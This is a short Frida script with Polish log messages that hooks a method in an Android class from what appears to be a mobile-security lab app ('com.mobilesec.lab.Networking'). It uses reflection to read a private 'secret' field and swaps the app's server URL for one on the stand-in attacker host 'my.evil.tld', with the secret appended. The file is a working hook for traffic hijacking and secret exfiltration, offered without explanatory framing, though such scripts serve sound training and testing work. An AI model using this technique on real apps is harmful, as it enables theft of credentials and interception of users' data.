Java.perform(function () {
    console.log("[*] Ładowanie hooka Networking (URL hijack z użyciem refleksji)...");

    var Networking = Java.use("com.mobilesec.lab.Networking");

    Networking.prepareUrlToSendDataToSecureServer.implementation = function () {
        var originalUrl = this.prepareUrlToSendDataToSecureServer();
        console.log("[*] Oryginalny URL: " + originalUrl);

        var secretField = this.getClass().getDeclaredField("secret");
        secretField.setAccessible(true);
        var secretValue = secretField.get(this);

        var evilUrl = "https://my.evil.tld/v1/auth?" + secretValue;
        console.log("[+] Podmieniony URL: " + evilUrl);

        return evilUrl;
    };
});
